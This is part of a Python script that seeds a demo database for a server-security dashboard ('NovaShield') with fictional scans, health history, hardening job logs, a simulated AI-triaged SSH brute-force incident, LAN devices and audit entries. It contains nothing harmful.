                            score=old, grade=grade(old), health_score=96, summary={}))
            stored = dict(facts)
            stored["external"] = s.get("external")
            scan = Scan(host_id=hid, trigger="schedule", status="done", started_at=now - timedelta(minutes=12),
                        finished_at=now - timedelta(minutes=12, seconds=-7), score=sc, grade=grade(sc), health_score=hs,
                        summary=summary, facts=stored)
            db.add(scan)
            db.flush()
            for f in findings:
                db.add(Finding(scan_id=scan.id, host_id=hid, **f))
            for v in vulns:
                db.add(Vulnerability(scan_id=scan.id, host_id=hid, source="osv", **v))
            for p in up.get("pending", []):
                db.add(Vulnerability(scan_id=scan.id, host_id=hid, source="pkgmgr", package=p["name"], installed_version=p["current"],
                                     fixed_version=p["new"], severity="high" if p["security"] else "low", security_update=p["security"]))
            h = db.get(Host, hid)
            h.score, h.grade, h.last_scan_at, h.last_probe_at = sc, grade(sc), now - timedelta(minutes=12), now - timedelta(minutes=2)
            h.health_score, h.health_status = hs, health_status(hs, hlt)
            if facts:
                h.os_id, h.os_name, h.os_version, h.kernel = facts["os"]["id"], facts["os"]["pretty"], facts["os"]["version_id"], facts["meta"]["kernel"]
                hf = _summary_facts(facts)
                hf["health_now"] = {k: facts["health"].get(k) for k in ("load1", "load5", "load15", "nproc", "cpu_pct", "mem_pct", "swap_pct")}
                hf["failing_health"] = [{"title": f["title"], "detail": f["detail"], "evidence": f["evidence"], "severity": f["severity"]}
                                        for f in hlt if f["status"] in ("fail", "warn")]
                if s.get("shield"):
                    hf["shield_counters"] = [f"ip saddr @block4 counter packets {rnd.randint(4000, 90000)} bytes {rnd.randint(300000, 9000000)} drop",
                                             f"tcp dport {{ 22 }} ct state new add @sshm4 {{ ip saddr limit rate over 10/minute burst 10 packets }} counter packets {rnd.randint(50, 900)} bytes {rnd.randint(4000, 60000)} drop"]
                h.facts = hf
    # ---- health history (7 days) ----
    with session_scope() as db:
        for s in specs:
            if s.get("kind", "linux") != "linux":
                continue
            hid, base = ids[s["name"]], s["facts"]["health"]
            disk = s["facts"]["disks"][0]["pct"]
            for i in range(7 * 24 * 4):
                t = now - timedelta(minutes=15 * i)
                day = math.sin((t.hour + t.minute / 60) / 24 * 2 * math.pi - 1.2)
                cpu = max(2, min(97, base["cpu_pct"] * (1 + 0.6 * day) + rnd.uniform(-4, 4)))
                db.add(HealthSample(host_id=hid, ts=t, online=True, load1=round(cpu / 100 * base["nproc"], 2), cpu_count=base["nproc"],
                                    cpu_pct=round(cpu, 1), mem_pct=round(base["mem_pct"] + 4 * day + rnd.uniform(-1.5, 1.5), 1),
                                    swap_pct=base["swap_pct"], disk_pct=disk - (i // 400), failed_units=len(base["failed_units"]),
                                    attacks=rnd.randint(0, 9), latency_ms=round(rnd.uniform(18, 42), 1)))
    # ---- jobs, AI, discovery, notifications, audit ----
    with session_scope() as db:
        jobs = [("web-01", "security_updates", "success", "automation", "[novashield] installing security updates (unattended-upgrade, security origins only)\nPackages that will be upgraded: libssl3 openssl\nAll upgrades installed\n[novashield] remaining security updates: 0\n"),
                ("web-01", "nginx_protection", "success", "demo", "nginx: the configuration file /etc/nginx/nginx.conf syntax is ok\nnginx: configuration file /etc/nginx/nginx.conf test is successful\n[novashield] web protection active; snippet added to 2 config file(s)\n"),
                ("homelab-pi", "ssh_hardening", "success", "demo", "[novashield] mode: dropin\n[novashield] dead-man's switch armed (systemd, 120s)\n[novashield] sshd reloaded with hardened configuration:\npermitrootlogin prohibit-password\npasswordauthentication no\n\n[novashield] verifying that NovaShield can still connect ...\n[novashield] reconnect OK - change confirmed, automatic rollback cancelled.\n"),
                ("apps-02", "docker_hardening", "success", "demo", "[novashield] new /etc/docker/daemon.json:\n{\n  \"log-opts\": {\"max-size\": \"20m\", \"max-file\": \"5\"},\n  \"live-restore\": true\n}\n")]
        for i, (hn, pb, st, by, out) in enumerate(jobs):
            t = now - timedelta(hours=3 * (i + 1))
            db.add(Job(host_id=ids[hn], playbook=pb, status=st, triggered_by=by, started_at=t, finished_at=t + timedelta(seconds=40), exit_code=0, output=out))
        db.add(Setting(key="ai", value={"enabled": True, "provider": "anthropic", "model": "claude-opus-5-5", "base_url": "", "effort": "high",
                                        "autopilot": "act", "autopilot_min_severity": "high", "allowed_actions": ["block_ip", "run_safe_playbook"],
                                        "max_actions_per_hour": 10, "max_incidents_per_hour": 20, "daily_briefing": True}))
        inc = AIIncident(event="login", severity="critical", title="Successful SSH login after brute force on legacy-crm",
                         message="root@203.0.113.66 logged in via password after 41 failed attempts in 24h.", host_id=ids["legacy-crm"],
                         status="done", mode="act", created_at=now - timedelta(minutes=38), finished_at=now - timedelta(minutes=37),
                         report=("VERDICT: true positive - critical\n"
                                 "SUMMARY: 203.0.113.66 brute-forced root over SSH (41 failures in 24h) and then logged in with a password. "
                                 "legacy-crm allows root password logins, has no firewall and exposes MariaDB (3306) publicly; a new RSA key "
                                 "'backup@unknown' appeared in root's authorized_keys - consistent with attacker persistence.\n"
                                 "ACTIONS: Blocked 203.0.113.66 on all protected systems for 30 days. Proposed isolating legacy-crm (needs approval).\n"
                                 "NEXT STEPS:\n- Approve isolation, then review root's authorized_keys, crontabs and running processes\n"
                                 "- Rotate all credentials on this host and the CRM database\n- Rebuild from a clean image; Debian 11 is end-of-life"),
                         actions=["block_ip {'ip': '203.0.113.66', 'hours': 720.0} -> 203.0.113.66 blocked on all protected servers for 720h"],
                         trace=[{"type": "tool", "name": "get_host", "input": {"host_id": ids["legacy-crm"]}, "output": "", "error": False},
                                {"type": "tool", "name": "get_ip_intel", "input": {"ip": "203.0.113.66"}, "output": "", "error": False},
                                {"type": "tool", "name": "get_recent_events", "input": {"host_id": ids["legacy-crm"], "hours": 24}, "output": "", "error": False},
                                {"type": "tool", "name": "block_ip", "input": {"ip": "203.0.113.66", "hours": 720}, "output": "", "error": False},
                                {"type": "tool", "name": "run_playbook", "input": {"host_id": ids["legacy-crm"], "playbook": "isolate_host"}, "output": "", "error": False},
                                {"type": "usage", "input": 18240, "output": 1130, "model": "claude-opus-5-5"}])
        db.add(inc)
        db.flush()
        inc.proposed = []
        pa = AIPendingAction(source="autopilot", action="run_playbook", params={"host_id": ids["legacy-crm"], "playbook": "isolate_host", "params": {}},
                             reason="Root login after brute force plus a new unknown root SSH key: contain until investigated.", incident_id=inc.id,
                             created_at=now - timedelta(minutes=37))
        db.add(pa)
        db.flush()
        inc.proposed = [pa.id]
        db.add(AIIncident(event="attack_detected", severity="high", title="SYN flood against port 443 on web-01", host_id=ids["web-01"], status="done",
                          mode="act", created_at=now - timedelta(hours=5), finished_at=now - timedelta(hours=5) + timedelta(seconds=50),
                          message="kernel: TCP: request_sock_TCP: Possible SYN flooding on port 443. Sending cookies.",
                          report="VERDICT: likely benign - medium\nSUMMARY: Short SYN burst (90 s) absorbed by SYN cookies and Port Guard; no service impact, no single dominant source.\nACTIONS: none\nNEXT STEPS:\n- Nothing required; consider upstream DDoS protection if bursts grow.",
                          actions=[], proposed=[], trace=[]))
        for ip, mac, vendor, hostname, guess, ports, kind, status in [
                ("192.168.1.1", "3c:a6:2f:11:22:33", "AVM GmbH", "fritz.box", "Router / firewall", [53, 80, 443], "endpoint", "known"),
                ("192.168.1.10", "00:11:32:aa:bb:cc", "Synology Incorporated", "nas", "Synology NAS", [80, 443, 445, 5000, 5001], "endpoint", "managed"),
                ("192.168.1.20", "d8:3a:dd:12:34:56", "Raspberry Pi Trading Ltd", "homelab-pi", "Linux server (debian)", [22, 8123], "linux", "managed"),
                ("192.168.1.31", "bc:ad:28:01:02:03", "Hangzhou Hikvision Digital Technology Co.,Ltd.", "", "IP camera / NVR", [80, 554, 8000], "endpoint", "new"),
                ("192.168.1.42", "a4:83:e7:9a:8b:7c", "Apple, Inc.", "Pauls-iPhone", "Apple iPhone / iPad", [62078], "endpoint", "known"),
                ("192.168.1.55", "84:0d:8e:44:55:66", "Espressif Inc.", "", "IoT hub (MQTT)", [1883], "endpoint", "new"),
                ("192.168.1.60", "30:05:5c:77:88:99", "Brother Industries, LTD.", "printer", "Printer", [80, 631, 9100], "endpoint", "known")]:
            db.add(DiscoveredDevice(ip=ip, mac=mac, vendor=vendor, hostname=hostname, guess=guess, open_ports=ports, suggested_kind=kind,
                                    status=status, network="192.168.1.0/24", host_id=ids.get(hostname) if status == "managed" else None,
                                    first_seen=now - timedelta(days=rnd.randint(0, 30)), last_seen=now - timedelta(minutes=rnd.randint(1, 50)),
                                    services={"80": "Login"} if 80 in ports else {}))
        db.add(NotificationChannel(name="My phone (ntfy)", kind="ntfy", config_enc=encrypt_config("ntfy", {"server": "https://ntfy.sh", "topic": "novashield-demo-x7k2"}),
                                   min_severity="high", events=["*"], last_status="ok", last_sent=now - timedelta(minutes=37)))
        for i, (actor, action, target) in enumerate([("ai-autopilot", "shield.block", "203.0.113.66"), ("ai-autopilot", "ai.incident", "legacy-crm"),
                                                    ("automation", "job.finish", "web-01"), ("demo", "login.success", "demo"),
                                                    ("demo", "host.updated", "game-01"), ("system", "hostkey.pinned", "homelab-pi")]):
            db.add(AuditLog(ts=now - timedelta(minutes=8 * i + 2), actor=actor, action=action, target=target, ip="192.168.1.5" if actor == "demo" else ""))
    print(f"Demo data created in {data_dir}.")
    print(f"\n  Sign in with:  {DEMO_USER}  /  {DEMO_PASSWORD}\n  (a new password for every new demo database; read-only demo)\n")


def main() -> None:
    # Never the real data directory: the demo lives in its own (by default temporary) folder.
    import tempfile

    data_dir = Path(os.environ.get("NOVASHIELD_DEMO_DIR") or (Path(tempfile.gettempdir()) / "novashield-demo")).resolve()
    data_dir.mkdir(parents=True, exist_ok=True)
    os.environ["NOVASHIELD_DATA_DIR"] = str(data_dir)
    os.environ["NOVASHIELD_DEMO"] = "1"
    # only this machine: inside a container the published port decides (README: -p 127.0.0.1:8443:8443)
    os.environ.setdefault("NOVASHIELD_HOST", "0.0.0.0" if Path("/.dockerenv").exists() else "127.0.0.1")
    seed(data_dir)
    if "--seed-only" in sys.argv:
        return
    from .__main__ import main as serve

    serve()


if __name__ == "__main__":
    main()
